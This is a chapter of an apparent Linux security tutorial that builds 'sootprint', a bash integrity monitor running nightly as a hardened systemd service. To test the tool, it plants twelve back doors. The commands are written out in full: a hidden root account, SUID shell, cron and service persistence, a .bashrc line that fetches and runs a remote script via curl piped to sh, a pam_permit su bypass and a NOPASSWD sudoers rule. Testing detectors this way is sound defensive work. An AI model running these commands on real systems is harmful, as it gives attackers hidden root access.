---
title: "F1.5: Every night, and twelve back doors"
group: "Level 1: Solid (sootprint)"
summary: Install sootprint properly, let it run every night in a locked-down service, then attack a server in twelve ways and count what it finds.
decks: [sysrecon-linux]
labs: [linux-scheduled-tasks, linux-hardening]
tags: [linux, bash, systemd, detection]
---
## What you'll build

Every night at ten past three, all servers are asked, and one report is written. Then you play the attacker. `attack.sh` leaves twelve back doors on `web1`, and the next report says:

```text
# grep -E '^(ALARM|[0-9]+ (of|alarm))|^==' /var/lib/sootprint/report
2 of 3 machines are as approved
== web1
ALARM  account systemd-helper is new
ALARM  altered /usr/bin/lsof is new
ALARM  capability /usr/local/bin/pyhton is new
ALARM  file /etc/pam.d/su is changed
ALARM  file /etc/sudoers.d/README2 is new
ALARM  file /etc/systemd/system/dbus-org.service is new
ALARM  file /etc/systemd/system/multi-user.target.wants/dbus-org.service is new
ALARM  file /home/ubuntu/.bashrc is changed
ALARM  file /var/spool/cron/crontabs/www-data is new
ALARM  key ubuntu/SHA256:3ffpjVrPLWnprn47/D8EFvs1P6try/qIxnsujQlOPqc is new
ALARM  port tcp/0.0.0.0:31337 is new
ALARM  suid /var/tmp/.cache is new
ALARM  unit dbus-org.service is new
13 alarms, 6 notices
```

Eleven of twelve. You'll see which one is missing, and why no tool of this kind can find it.

## What you'll learn

- testing a security tool by attacking it
- where Linux lets things start by themselves
- installing a program so that an update can't leave half of it
- a systemd service that can do almost nothing
- a report whose text is a test

> [!PITFALL]
> `attack.sh` really breaks the machine it runs on. Use a practice machine that you can throw away. The script refuses to start unless you type the name of the machine.

## Break it: attack your own tool

These are twelve common ways to come back to a server:

```bash
useradd -o -u 0 -M -s /bin/bash systemd-helper                                             # 1 a second root
ssh-keygen -qt ed25519 -N '' -C mallory -f /tmp/k; mkdir -p /home/ubuntu/.ssh
cat /tmp/k.pub >>/home/ubuntu/.ssh/authorized_keys; rm /tmp/k*                             # 2 a key
cp /bin/bash /var/tmp/.cache; chmod 4755 /var/tmp/.cache                                   # 3 a shell with root's rights
echo '* * * * * /var/tmp/.cache' >/tmp/c; crontab -u www-data /tmp/c; rm /tmp/c            # 4 a cron job
printf '[Service]\nExecStart=/bin/sleep infinity\n[Install]\nWantedBy=multi-user.target\n' >/etc/systemd/system/dbus-org.service
systemctl enable -q dbus-org.service                                                       # 5 a service
echo '(curl -s http://198.51.100.23/x | sh &) 2>/dev/null' >>/home/ubuntu/.bashrc          # 6 when ubuntu logs in
printf '#!/bin/sh\nexec /usr/bin/last-real "$@"\n' >/usr/bin/lsof                          # 7 a program replaced
cp "$(readlink -f "$(command -v python3)")" /usr/local/bin/pyhton; setcap cap_setuid+ep /usr/local/bin/pyhton  # 8 a single right of root
systemd-run -q --unit=nm-applet nc -lk 0.0.0.0 31337                                       # 9 a listener
echo 'ubuntu ALL=(ALL) NOPASSWD: ALL' >/etc/sudoers.d/README2; chmod 440 /etc/sudoers.d/README2  # 10 a sudo rule
echo 'auth sufficient pam_permit.so' | cat - /etc/pam.d/su >/tmp/su; cat /tmp/su >/etc/pam.d/su; rm /tmp/su  # 11 any password will do
cp /usr/bin/python3 /tmp/x; /tmp/x -c "import time; time.sleep(7200)" & sleep 1; rm /tmp/x      # 12 a program without a file
```

How good is the version from F1.4? We take a print of `web1` before the attack and one after it, with the old version and with the new one:

```text
$ ./sootprint diff before after | grep ^ALARM     # the version from F1.4
ALARM  account systemd-helper is new
ALARM  file /etc/pam.d/su is changed
ALARM  file /etc/sudoers.d/README2 is new
ALARM  file /etc/systemd/system/dbus-org.service is new
ALARM  file /etc/systemd/system/multi-user.target.wants/dbus-org.service is new
ALARM  key ubuntu/SHA256:lEjv4Kdtfnh5N3NkjXdiUklx96U4BKBWZD/lUfsOHzs is new
ALARM  port tcp/0.0.0.0:31337 is new
ALARM  suid /var/tmp/.cache is new
ALARM  unit dbus-org.service is new
$ ./sootprint diff before after | grep ^ALARM     # the version from F1.5
ALARM  account systemd-helper is new
ALARM  altered /usr/bin/lsof is new
ALARM  capability /usr/local/bin/pyhton is new
ALARM  file /etc/pam.d/su is changed
ALARM  file /etc/sudoers.d/README2 is new
ALARM  file /etc/systemd/system/dbus-org.service is new
ALARM  file /etc/systemd/system/multi-user.target.wants/dbus-org.service is new
ALARM  file /home/ubuntu/.bashrc is changed
ALARM  file /var/spool/cron/crontabs/www-data is new
ALARM  key ubuntu/SHA256:lEjv4Kdtfnh5N3NkjXdiUklx96U4BKBWZD/lUfsOHzs is new
ALARM  port tcp/0.0.0.0:31337 is new
ALARM  suid /var/tmp/.cache is new
ALARM  unit dbus-org.service is new
```

The old version found seven of the twelve. It was never told to look at crontabs of users, at `.bashrc`, at programs from packages, or at **capabilities**, which are single rights of root that a file can carry. You wouldn't have found that out by reading the code. All tests passed, too, because the tests only know what you know.

## Step 1: look in more places

Four things are new in `collect.sh`.

**More folders.** `/usr/local`, `/opt`, the crontabs, and in each home folder the files that run when somebody logs in.

**Capabilities**, with `getcap -r /`. A copy of Python with `cap_setuid` becomes root with one line of code, and has no SUID bit that you could see in `ls`.

**Programs that aren't what was installed.** Each package brings a list with a checksum for every file, and `dpkg --verify` compares them:

```bash
# which files of the installed packages aren't what was installed? (Settings are reported as files.)
collect_altered() {
  local what kind path
  # dpkg answers 1 when it has found something
  { dpkg --verify || [ $? = 1 ]; } |
    while read -r what kind path; do
      [ -n "$path" ] || path=$kind
      if [ "$kind" = c ]; then continue; fi
      if [[ $what == missing && $path == /usr/share/* ]]; then continue; fi     # manuals and translations, often left out
      fact altered "$path" "$what"
    done
}
```

`dpkg` answers with 1 if it has found a difference, and with 2 if it couldn't work. Only the 1 is fine. That's the same difference between a finding and a failure as in our own program.

**One process for many files.** The old version started `sha256sum` and `cut` for every single file. The new one hands over all names at once:

```bash
# hashes_of: read paths that end with a zero byte, fill SUM[path]. One process for all of them.
hashes_of() {
  local line
  while IFS= read -r -d '' line; do
    SUM[${line:66}]=${line:0:32}
  done < <(xargs -0 -r sha256sum -z --)
}
```

Starting a process costs about a millisecond. That's nothing, until you do it 2,000 times:

```text
$ cd ~/sootprint; time sudo bash lib/collect.sh file > /dev/null

real    0m1.406s
user    0m0.001s
sys     0m0.006s
```
```text
$ time sudo bash ~/old/lib/collect.sh file > /dev/null

real    0m2.678s
user    0m0.005s
sys     0m0.001s
```

The second time is that of the old version, and it looked at fewer files.

## Step 2: number twelve

```text
web1$ ps -eo pid,user,args | grep '[/]tmp/x'
   1338 root     /tmp/x -c import time; time.sleep(7200)
web1$ sudo ls -l /proc/$(pgrep -f '^/tmp/x')/exe
lrwxrwxrwx 1 root root 0 Dec 24 19:14 /proc/1338/exe -> '/tmp/x (deleted)'
```

The program is running, and its file has been deleted. It isn't in `/etc`, it won't come back after a restart, and it hasn't opened a port. sootprint compares **what's configured**, and this is only a process.

Could you add a kind for processes? They come and go all day, so there would be a report every night, and after a week nobody would read it. A tool that finds everything finds nothing. For running programs you need something that watches **while things happen**, such as `auditd`. In the practice at the end, you'll add the one case that's always suspicious.

> [!TIP]
> Write down what your tool can't see, next to what it can. The next person will otherwise believe that no report means no attacker.

## Step 3: install it in one move

```bash
new=$(mktemp -d /usr/local/lib/sootprint.XXXXXX)
install -Dm755 -t "$new" sootprint
install -Dm644 -t "$new/lib" lib/*.sh
chmod 755 "$new"
bash "$new/sootprint" kinds >/dev/null                    # it must run before it replaces the old one
rm -rf /usr/local/lib/sootprint.old
[ ! -e /usr/local/lib/sootprint ] || mv /usr/local/lib/sootprint /usr/local/lib/sootprint.old
mv "$new" /usr/local/lib/sootprint
rm -rf /usr/local/lib/sootprint.old
ln -sfn /usr/local/lib/sootprint/sootprint /usr/local/bin/sootprint
```

The new version is put together in a folder next to the old one, and it has to **run** before it replaces anything. Then two `mv` commands swap them. If you copied file by file into the live folder instead, the nightly run could start in the middle, with a new `sootprint` and an old `lib/`.

The rule for `sudo` gets the same care. A mistake in one file in `/etc/sudoers.d` can lock everybody out of `sudo`. So the new one is checked with `visudo -c` first. Its name starts with a dot until then, and `sudo` ignores files with a dot in their name.

On the servers, `authorized_keys` belongs to **root**, and `soot` can only read it. Whoever gets in as `soot` can't let anybody else in.

## Step 4: a service with nothing to steal

The program that asks the servers has a key, and it reads what other machines send. If one of them finds a hole in it, how much can they do? As little as possible:

```text
ExecStart=/usr/local/lib/sootprint/sootprint nightly
# 1 means that there's something to report. That isn't a failure of the program.
SuccessExitStatus=1
TimeoutStartSec=30min
StateDirectory=sootprint
StateDirectoryMode=0700

CapabilityBoundingSet=
LockPersonality=yes
MemoryDenyWriteExecute=yes
NoNewPrivileges=yes
PrivateDevices=yes
PrivateTmp=yes
ProtectClock=yes
ProtectControlGroups=yes
ProtectHome=yes
ProtectHostname=yes
ProtectKernelLogs=yes
ProtectKernelModules=yes
ProtectKernelTunables=yes
ProtectProc=invisible
ProtectSystem=strict
RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6
RestrictNamespaces=yes
RestrictRealtime=yes
RestrictSUIDSGID=yes
SystemCallArchitectures=native
SystemCallFilter=@system-service
SystemCallFilter=~@privileged @resources
UMask=0077
```

```text
$ systemd-analyze security sootprint.service --no-pager | tail -1
→ Overall exposure level for sootprint.service: 1.3 OK :-)
```

`ProtectSystem=strict` makes the whole system read-only for it, except for its own folder. `CapabilityBoundingSet=` without a value takes all special rights away, for good.

`SuccessExitStatus=1` is easily forgotten. Our program answers with 1 when there's something to report. Without this line, systemd would call each night with news a failure. You'd get used to red, and then you'd miss the night when it really breaks.

## Step 5: the report, and who reads it

```text
# systemctl list-timers sootprint.timer --no-pager | head -2 | cut -c 1-99
NEXT                        LEFT LAST PASSED UNIT            ACTIVATES
Fri 2026-12-25 03:11:01 UTC   7h -         - sootprint.timer sootprint.service
# tail -3 /var/lib/sootprint/report
seal sparkbox 09ddb079a6b9d5f858cbae8f7e92633fb3200b501dbb0724c02f50f79ae5498b
seal web1 4a9d7d35727fba0e7945d2cd417406e12675be22d566771261d8c554db7d20c2
seal db1 b48f15b6edcc6a5ceb39c65a991e84823eecd5fd40b81a4a7c6e45538aea42c5
```

The first line of the report always says how many machines are as approved, even if all are. **A report that comes only when something's wrong can't be told apart from one that's broken.** If it doesn't arrive one morning, that's an alarm as well.

The last lines are the seals from F1.3. As soon as the report leaves the machine, they're somewhere else, and nobody can write the memory again without being noticed. `SOOT_TELL` names a program that gets the report on its standard input. It could send a mail, or post it to a chat.

## Step 6: a test that you read

How do you test the text of a report? Not by looking for single words. The whole report is stored in the project, and the test compares:

```text
1 of 3 machines are as approved

== web1
ALARM  key bo/two is new
        | bo@laptop
        (somebody can log in with a different key)
1 alarm, 0 notices

== down
ALARM  never seen: ssh: connect to host down port 22: Connection timed out

seal web1 <seal>
seal web2 <seal>
seal down <seal>
```

If you change how a report looks, the test fails, and shows the difference. If it's what you wanted, you accept it with `APPROVE=1 bash tests/run.sh the_report`. In a review, everybody can see what your change does to a real report.

> [!PITFALL]
> Read it before you accept it. The first version of this file said that `web1` had sent a broken print. It was the fake server in the test that was broken, and the test would have stayed green for ever.

One more test checks the design. Only `collect.sh` and `fleet.sh` may touch the machine:

```bash
test_no_file_but_facts_looks_at_the_machine() {
  # the design as a test: these files may use only text tools
  same "" "$(grep -nE '\b(find|ss|systemctl|dpkg|getcap|ssh|curl)\b' "$HERE"/../lib/{facts,compare}.sh | grep -v '#' || true)"
}
```

```text
$ bash tests/run.sh
53 passed, 0 failed
```

## Practice

**1.** Add the kind `ghost`: running programs whose file is gone, as in number twelve. After an update, this also happens to honest programs, so what do you do about them?

:::solution One way to do it
```bash
# which programs are running from a file that isn't there any more?
collect_ghost() {
  local link target
  for link in "$ROOT"/proc/[0-9]*/exe; do
    target=$(readlink "$link") || continue            # a thread of the kernel, or it has just ended
    [[ $target == *' (deleted)' ]] && fact ghost "${target% (deleted)}" "running"
  done | sort -u
}
```

The name is the path and not the process number, since the number changes with every start. After an update, `/usr/sbin/sshd` may show up here until it's restarted. That's worth a notice, because the old version with the old holes is still running. `/tmp`, `/dev/shm` and `/var/tmp` are worth an alarm:

```text
alarm    ghost    /tmp/*        no honest program runs from there and then deletes itself
alarm    ghost    /var/tmp/*    no honest program runs from there and then deletes itself
alarm    ghost    /dev/shm/*    no honest program runs from there and then deletes itself
```
:::

**2.** Mallory replaces `/usr/bin/dpkg` with a program that always says that all is well. What does sootprint report?

:::answer
Nothing about `altered` any more. But if the watcher took a print between the break-in and the replacement, that's reported until somebody approves it. If you want more, keep the checksums of the few programs that sootprint itself needs on the watcher, and compare them there. In the end, though, a machine can't be a witness against itself.
:::

**3.** `RandomizedDelaySec=10min` is in the timer. For one watcher, what's the use?

:::answer
None for the watcher, but for everything that it shares with others. If each team starts its nightly jobs at 03:00 sharp, the network and the storage have a bad minute at 03:00 every night. It also makes it a little harder for somebody to put everything in order just before the visit.
:::

## The files

`install.sh` and `attack.sh` have to be executable: `chmod +x install.sh attack.sh`.

:::solution sootprint
```bash
#!/bin/bash
# sootprint: what does this machine look like, and what has changed?
set -euo pipefail
export LC_ALL=C                         # the same order of lines on every machine
HERE=$(dirname "$(readlink -f "$0")")
# shellcheck source=lib/facts.sh
. "$HERE/lib/facts.sh"
# shellcheck source=lib/compare.sh
. "$HERE/lib/compare.sh"
# shellcheck source=lib/store.sh
. "$HERE/lib/store.sh"
# shellcheck source=lib/fleet.sh
. "$HERE/lib/fleet.sh"

usage() {
  cat <<'END'
usage: sootprint COMMAND

  collect [KIND...]     print the facts about this machine (all kinds, or only these)
  check FILE            is FILE a complete snapshot?
  kinds                 list the kinds of facts
  diff OLD NEW          what changed between two snapshots, judged by the rules

  visit [HOST...]       ask all machines (or only these) how they are, and remember it
  nightly               visit everybody, write one report about all, and hand it to $SOOT_TELL
  add HOST FILE         remember a snapshot of HOST
  changes HOST          what differs from the state that somebody approved
  approve HOST [N] WHY  the last snapshot (or number N) is how it should be
  log HOST              everything that has been remembered
  show HOST N           print snapshot number N
  verify HOST [SEAL]    has anybody changed the memory?

The answer of diff and changes: 0 nothing to report, 1 there's something, 2 it couldn't be done.
END
}

fail() { echo "sootprint: $*" >&2; exit 2; }

# collect KIND...: one complete snapshot. Each kind is collected by a process of its own.
collect() {
  local kind status
  for kind in "$@"; do
    status=0
    timeout "${SOOT_PATIENCE:-60}" bash "$HERE/lib/collect.sh" "$kind" </dev/null >"$work/out" 2>"$work/err" ||
      status=$?
    if [ "$status" = 0 ]; then
      cat "$work/out"
      fact looked "$kind" "$(wc -l <"$work/out")"
    else
      [ "$status" != 124 ] || echo "took too long" >"$work/err"
      fact unknown "$kind" "$(tail -n 1 "$work/err")"
    fi
  done >"$work/facts"
  sort -u "$work/facts" | seal_snapshot "$(uname -n)" "$(date -u +%FT%TZ)"
}

# differences OLD NEW: compare two snapshots, print a report, and say if there's something in it
differences() {
  local today rules=${SOOT_RULES:-$HERE/rules} over
  today=${SOOT_TODAY:-$(date -u +%F)}
  check_snapshot <"$1" || fail "$1 can't be used"
  check_snapshot <"$2" || fail "$2 can't be used"
  read_rules "$rules" "$today" || exit 2
  compare "$1" "$2" >"$work/changes"
  judge <"$work/changes" >"$work/judged"
  report <"$work/judged"
  for over in "${RULE_OVER[@]}"; do echo "$over"; done
  [ ! -s "$work/judged" ] && [ ${#RULE_OVER[@]} = 0 ]
}

# changes HOST: the last snapshot against the approved one
changes() {
  local host=$1 seen approved failed old=0
  seen=$(last seen) approved=$(last approved) failed=$(last failed)
  if [ -z "$seen" ]; then
    echo "ALARM  never seen: $(cut -f 4 <<<"${failed:-$'\t\t\t'nobody has asked it}")"; return 1
  fi
  if [ -n "$failed" ] && [ "${failed%%$'\t'*}" -gt "${seen%%$'\t'*}" ]; then
    echo "ALARM  no answer since $(cut -f 2 <<<"$seen"): $(cut -f 4 <<<"$failed")"
    old=1                                # what follows is about the last answer
  fi
  if [ -z "$approved" ]; then
    echo "nothing is approved yet: look at it, and then: sootprint approve $host 'why'"; return 1
  fi
  snapshot_of "$host" "$approved" >"$work/approved"
  snapshot_of "$host" "$seen" >"$work/seen"
  differences "$work/approved" "$work/seen" && [ "$old" = 0 ]
}

# all_changes: a summary with one line for each machine, and then what there is to say about them
all_changes() {
  local name good=0 answer
  for name in "${NAMES[@]}"; do
    if answer=$(bash "$HERE/sootprint" changes "$name" 2>&1); then good=$((good + 1)); continue; fi
    printf '\n== %s\n%s\n' "$name" "$answer"
  done >"$work/details"
  echo "$good of ${#NAMES[@]} machines are as approved"
  cat "$work/details"
  [ "$good" = ${#NAMES[@]} ]
}

# nightly: the report is written in full before anybody can see it
nightly() {
  local status=0 name
  visit_all "${NAMES[@]}"
  all_changes >"$work/report" || status=$?
  for name in "${NAMES[@]}"; do
    printf 'seal %s %s\n' "$name" "$(tail -n 1 "$STORE/$name/log" | cut -f 6)"
  done >"$work/seals"
  { cat "$work/report"; echo; cat "$work/seals"; } >"$STORE/report.new"
  mv "$STORE/report.new" "$STORE/report"
  if [ -n "${SOOT_TELL:-}" ]; then "$SOOT_TELL" "$status" <"$STORE/report"; fi
  return "$status"
}

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
command=${1:-help}
[ $# = 0 ] || shift
case $command in
  collect)
    mapfile -t known < <(bash "$HERE/lib/collect.sh")
    for kind in "$@"; do
      [[ " ${known[*]} " == *" $kind "* ]] || fail "there's no kind '$kind', see: sootprint kinds"
    done
    [ $# -gt 0 ] || set -- "${known[@]}"
    collect "$@" ;;
  check) [ $# = 1 ] || fail "check needs one file"; check_snapshot <"$1" ;;
  diff) [ $# = 2 ] || fail "diff needs two files"; differences "$1" "$2" || exit 1 ;;
  visit)
    read_hosts "${SOOT_HOSTS:-$HERE/hosts}" || exit 2
    for name in "$@"; do [ -n "${ADDRESS[$name]:-}" ] || fail "there's no $name in the list of hosts"; done
    [ $# -gt 0 ] || set -- "${NAMES[@]}"
    visit_all "$@" ;;
  nightly) [ $# = 0 ] || fail "nightly needs nothing"; read_hosts "${SOOT_HOSTS:-$HERE/hosts}" || exit 2; nightly || exit 1 ;;
  add)
    [ $# = 2 ] || fail "add needs a host and a file"
    check_snapshot <"$2" || fail "$2 can't be used"
    open_store "$1"
    sum=$(keep_facts "$2")
    number=$(add_event seen "$sum" -)
    echo "$1: number $number" ;;
  changes) [ $# = 1 ] || fail "changes needs a host"; open_store "$1"; changes "$1" || exit 1 ;;
  approve)
    [ $# = 2 ] || [ $# = 3 ] || fail "approve needs a host, perhaps a number, and a reason"
    open_store "$1"
    if [ $# = 3 ]; then line=$(event "$2"); else line=$(last seen); fi
    [ -n "$line" ] || fail "there's no such snapshot of $1"
    IFS=$'\t' read -r seen _ sum _ <<<"$line"
    number=$(add_event approved "$sum" "number $seen, ${SUDO_USER:-$(id -un)}: ${*: -1}")
    echo "$1: number $number approves number $seen" ;;
  log)
    [ $# = 1 ] || fail "log needs a host"
    open_store "$1"
    awk -F '\t' '{ printf "%4d  %s  %-8s  %.8s  %s\n", $1, $2, $3, $4, $5 }' "$folder/log" ;;
  show)
    [ $# = 2 ] || fail "show needs a host and a number"
    open_store "$1"
    line=$(event "$2")
    [ -n "$line" ] || fail "$1 has no snapshot with the number $2"
    snapshot_of "$1" "$line" ;;
  verify) [ $# -ge 1 ] || fail "verify needs a host"; open_store "$1"; verify_store "${2:-}" || exit 1 ;;
  kinds) bash "$HERE/lib/collect.sh" ;;
  help | -h | --help) usage ;;
  *) usage >&2; exit 2 ;;
esac
```
:::

:::solution install.sh
```bash
#!/bin/bash
# install.sh watcher            this machine asks the others
# install.sh watched KEYFILE    this machine answers whoever has the key, and only with a snapshot
set -euo pipefail
cd "$(dirname "$0")"
[ "$(id -u)" = 0 ] || { echo "run it as root" >&2; exit 2; }
role=${1:-} key=${2:-}
case $role in
  watcher) user=sootwatch home=/var/lib/sootprint ;;
  watched)
    user=soot home=/etc/sootprint/home
    ssh-keygen -lf "$key" >/dev/null || { echo "'$key' isn't a public key" >&2; exit 2; } ;;
  *) sed -n '2,3s/^# //p' "$0" >&2; exit 2 ;;
esac

umask 022
new=$(mktemp -d /usr/local/lib/sootprint.XXXXXX)
install -Dm755 -t "$new" sootprint
install -Dm644 -t "$new/lib" lib/*.sh
chmod 755 "$new"
bash "$new/sootprint" kinds >/dev/null                    # it must run before it replaces the old one
rm -rf /usr/local/lib/sootprint.old
[ ! -e /usr/local/lib/sootprint ] || mv /usr/local/lib/sootprint /usr/local/lib/sootprint.old
mv "$new" /usr/local/lib/sootprint
rm -rf /usr/local/lib/sootprint.old
ln -sfn /usr/local/lib/sootprint/sootprint /usr/local/bin/sootprint

mkdir -p /etc/sootprint
id "$user" >/dev/null 2>&1 || useradd --system --shell /bin/sh --home-dir "$home" "$user"
if [ "$role" = watcher ]; then
  [ -e /etc/sootprint/rules ] || install -m644 rules /etc/sootprint/rules
  [ -e /etc/sootprint/hosts ] || install -m644 hosts /etc/sootprint/hosts
  install -d -o $user -g $user -m700 "$home" "$home/.ssh"
  [ -e "$home/.ssh/id_ed25519" ] || runuser -u $user -- ssh-keygen -qt ed25519 -N '' -C "sootprint@$(uname -n)" -f "$home/.ssh/id_ed25519"
  install -m644 units/sootprint.service units/sootprint.timer /etc/systemd/system/
  systemctl daemon-reload
  systemctl enable --now sootprint.timer
  echo "run \"install.sh watched KEYFILE\" on every machine you want to watch, this one too, with this key:"
  cat "$home/.ssh/id_ed25519.pub"
else
  # The files belong to root: whoever gets in as soot can't open more doors.
  install -d -m755 "$home" "$home/.ssh"
  printf 'restrict,command="sudo -n /usr/local/bin/sootprint collect" %s\n' "$(cat "$key")" >"$home/.ssh/authorized_keys"
  echo 'soot ALL=(root) NOPASSWD: /usr/local/bin/sootprint collect' >/etc/sudoers.d/.sootprint.new
  chmod 440 /etc/sudoers.d/.sootprint.new
  visudo -cqf /etc/sudoers.d/.sootprint.new
  mv /etc/sudoers.d/.sootprint.new /etc/sudoers.d/sootprint
  echo "$(uname -n) answers now"
fi
```
:::

:::solution rules
```text
# level  kind     name                             why
# The first line that fits decides. In a name, * stands for anything and ? for one character.
# `until=2027-01-31` before the reason makes a rule run out after that day.

ignore   file     /etc/.pwd.lock                   an empty file that programs lock
ignore   file     /etc/ld.so.cache                 written again after every update
ignore   file     /etc/resolv.conf                 comes from the network
ignore   file     /etc/passwd*                     `account` says what changed in it
ignore   file     /etc/shadow*                     `account` says what changed in it
ignore   file     /etc/group*                      `group` says what changed in it
ignore   file     /etc/gshadow*                    `group` says what changed in it

alarm    account  *                                who can log in has changed
alarm    key      *                                somebody can log in with a different key
alarm    group    sudo                             who can become root has changed
alarm    group    adm                              who can read all logs has changed
alarm    suid     *                                a program that runs with the rights of its owner
alarm    capability *                              a program that has some of the rights of root
alarm    altered  *                                a program isn't what its package installed
alarm    port     *                                something else listens for connections

alarm    file     /etc/ld.so.preload               would be loaded into every program
alarm    file     /etc/sudoers*                    who can become root has changed
alarm    file     /etc/pam.d/*                     decides who gets in
alarm    file     /etc/ssh/*                       decides who gets in
alarm    file     /etc/cron*                       starts by itself
alarm    file     /var/spool/cron/*                starts by itself
alarm    file     */.config/*                      starts by itself
alarm    file     /home/*                          runs when somebody logs in
alarm    file     /root/*                          runs when root logs in
alarm    file     /etc/systemd/system/*            starts by itself
alarm    unit     *                                starts by itself

notice   package  *
notice   *        *
```
:::

:::solution hosts
```text
# name     address
sparkbox   soot@192.0.2.10
web1       soot@192.0.2.20
db1        soot@192.0.2.30
```
:::

:::solution lib/collect.sh
```bash
#!/bin/bash
# Looks at the machine and prints facts. Reads only, never changes anything.
# collect.sh KIND prints the facts of one kind. Without KIND it lists the kinds.
set -euo pipefail
export LC_ALL=C
# shellcheck source=lib/facts.sh
. "$(dirname "${BASH_SOURCE[0]}")/facts.sh"
ROOT=${SOOT_ROOT:-}                     # the tests put a small made-up machine here

# who has an account, and can they log in with a password?
collect_account() {
  local name uid gid home shell state hash
  declare -A password=()
  while IFS=: read -r name hash _; do
    case $hash in
      '') state=none ;;                 # logs in without a password!
      '!'* | '*'*) state=locked ;;
      *) state="set" ;;
    esac
    password[$name]=$state
  done <"$ROOT/etc/shadow"
  while IFS=: read -r name _ uid gid _ home shell; do
    fact account "$name" "uid=$uid gid=$gid home=$home shell=$shell password=${password[$name]:-missing}"
  done <"$ROOT/etc/passwd"
}

# who is in which group?
collect_group() {
  local name gid members
  while IFS=: read -r name _ gid members; do
    fact group "$name" "gid=$gid members=$members"
  done <"$ROOT/etc/group"
}

# which keys open which account?
collect_key() {
  local user home file line
  while IFS=: read -r user _ _ _ _ home _; do
    for file in "$ROOT$home/.ssh/authorized_keys" "$ROOT$home/.ssh/authorized_keys2"; do
      [ -e "$file" ] || continue
      while read -r line || [ -n "$line" ]; do
        [[ $line == '' || $line == '#'* ]] && continue
        fact key "$user/$(ssh-keygen -lf - <<<"$line" | awk '{ print $2 }')" "$(key_options "$line")"
      done <"$file"
    done
  done <"$ROOT/etc/passwd"
}

# key_options LINE: the options and the comment, without the key itself
key_options() {
  sed -E 's/(ssh-(ed25519|rsa|dss)|ecdsa-sha2-[a-z0-9-]+|sk-[a-z0-9@.-]+) [A-Za-z0-9+/=]+ ?/| /' <<<"$1"
}

# hashes_of: read paths that end with a zero byte, fill SUM[path]. One process for all of them.
hashes_of() {
  local line
  while IFS= read -r -d '' line; do
    SUM[${line:66}]=${line:0:32}
  done < <(xargs -0 -r sha256sum -z --)
}

# describe KIND: read "mode owner path" records that end with a zero byte, print a fact for each file
describe() {
  local kind=$1 mode owner path record target
  local -a records=()
  declare -A SUM=()
  while IFS= read -r -d '' record; do records+=("$record"); done
  hashes_of < <(for record in "${records[@]}"; do path=${record#* * }; [ -L "$path" ] || printf '%s\0' "$path"; done)
  for record in "${records[@]}"; do
    read -r mode owner _ <<<"${record%%$'\n'*}"
    path=${record#* * }
    if [ -L "$path" ]; then
      target=$(readlink "$path"; echo .)
      fact "$kind" "${path#"$ROOT"}" "link=${target%$'\n'.}"
    else
      fact "$kind" "${path#"$ROOT"}" "mode=$mode owner=$owner sha256=${SUM[$path]:-unreadable}"
    fi
  done
}

# which programs run with the rights of their owner, whoever starts them?
collect_suid() {
  find "$ROOT/" -xdev -type f -perm /6000 -printf '%m %u:%g %p\0' | sed -z 's|^\([^ ]* [^ ]* \)//|\1/|' | describe suid
}

# which programs have single rights of root?
collect_capability() {
  local line path
  getcap -r "$ROOT/" 2>/dev/null |
    while IFS= read -r line; do
      path=${line% *}
      fact capability "/${path#"$ROOT/"}" "${line##* }"
    done
}

# which settings are there, and which files start something when somebody logs in or the clock strikes?
collect_file() {
  local home found place
  local -a places=()
  while IFS=: read -r _ _ _ _ _ home _; do
    for place in .bashrc .bash_profile .bash_login .bash_logout .profile .zshrc .ssh/config .ssh/rc .config/systemd .config/autostart; do
      found=$ROOT$home/$place
      if [ "$home" != / ] && [ -e "$found" ]; then places+=("$found"); fi
    done
  done < <(sort -t : -k 6,6 -u "$ROOT/etc/passwd")
  for place in /etc /usr/local /opt /var/spool/cron/crontabs /var/spool/cron/atjobs; do
    [ ! -e "$ROOT$place" ] || places+=("$ROOT$place")
  done
  find "${places[@]}" \( -type f -o -type l \) -printf '%m %u:%g %p\0' | describe file
}

# which files of the installed packages aren't what was installed? (Settings are reported as files.)
collect_altered() {
  local what kind path
  # dpkg answers 1 when it has found something
  { dpkg --verify || [ $? = 1 ]; } |
    while read -r what kind path; do
      [ -n "$path" ] || path=$kind
      if [ "$kind" = c ]; then continue; fi
      if [[ $what == missing && $path == /usr/share/* ]]; then continue; fi     # manuals and translations, often left out
      fact altered "$path" "$what"
    done
}

# what starts by itself?
collect_unit() {
  local name state _
  systemctl list-unit-files --state=enabled --no-legend --plain --no-pager |
    while read -r name state _; do
      fact unit "$name" "$state"
    done
}

# who listens for connections?
collect_port() {
  local proto address process _
  [ "$(id -u)" = 0 ] || { echo "only root sees which program listens" >&2; return 1; }
  ss -Hlntup |
    while read -r proto _ _ _ address _ process; do
      [[ $process =~ \"([^\"]+)\" ]] && process=${BASH_REMATCH[1]}
      fact port "$proto/$address" "${process:-the kernel}"
    done
}

# what's installed?
collect_package() {
  local name version state
  dpkg-query -W -f '${binary:Package}\t${Version}\t${db:Status-Status}\n' |
    while IFS=$'\t' read -r name version state; do
      [ "$state" = not-installed ] || fact package "$name" "$version $state"
    done
}

if [ $# = 0 ]; then
  compgen -A function collect_ | sed 's/^collect_//'
else
  "collect_$1"
fi
```
:::

:::solution units/sootprint.service
```text
[Unit]
Description=Ask all machines what they look like, and report what changed
Wants=network-online.target
After=network-online.target

[Service]
Type=oneshot
User=sootwatch
Environment=SOOT_HOSTS=/etc/sootprint/hosts SOOT_RULES=/etc/sootprint/rules
EnvironmentFile=-/etc/sootprint/settings
ExecStart=/usr/local/lib/sootprint/sootprint nightly
# 1 means that there's something to report. That isn't a failure of the program.
SuccessExitStatus=1
TimeoutStartSec=30min
StateDirectory=sootprint
StateDirectoryMode=0700

CapabilityBoundingSet=
LockPersonality=yes
MemoryDenyWriteExecute=yes
NoNewPrivileges=yes
PrivateDevices=yes
PrivateTmp=yes
ProtectClock=yes
ProtectControlGroups=yes
ProtectHome=yes
ProtectHostname=yes
ProtectKernelLogs=yes
ProtectKernelModules=yes
ProtectKernelTunables=yes
ProtectProc=invisible
ProtectSystem=strict
RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6
RestrictNamespaces=yes
RestrictRealtime=yes
RestrictSUIDSGID=yes
SystemCallArchitectures=native
SystemCallFilter=@system-service
SystemCallFilter=~@privileged @resources
UMask=0077
```
:::

:::solution units/sootprint.timer
```text
[Unit]
Description=Every night

[Timer]
OnCalendar=*-*-* 03:10
RandomizedDelaySec=10min
Persistent=true

[Install]
WantedBy=timers.target
```
:::

:::solution attack.sh
```bash
#!/bin/bash
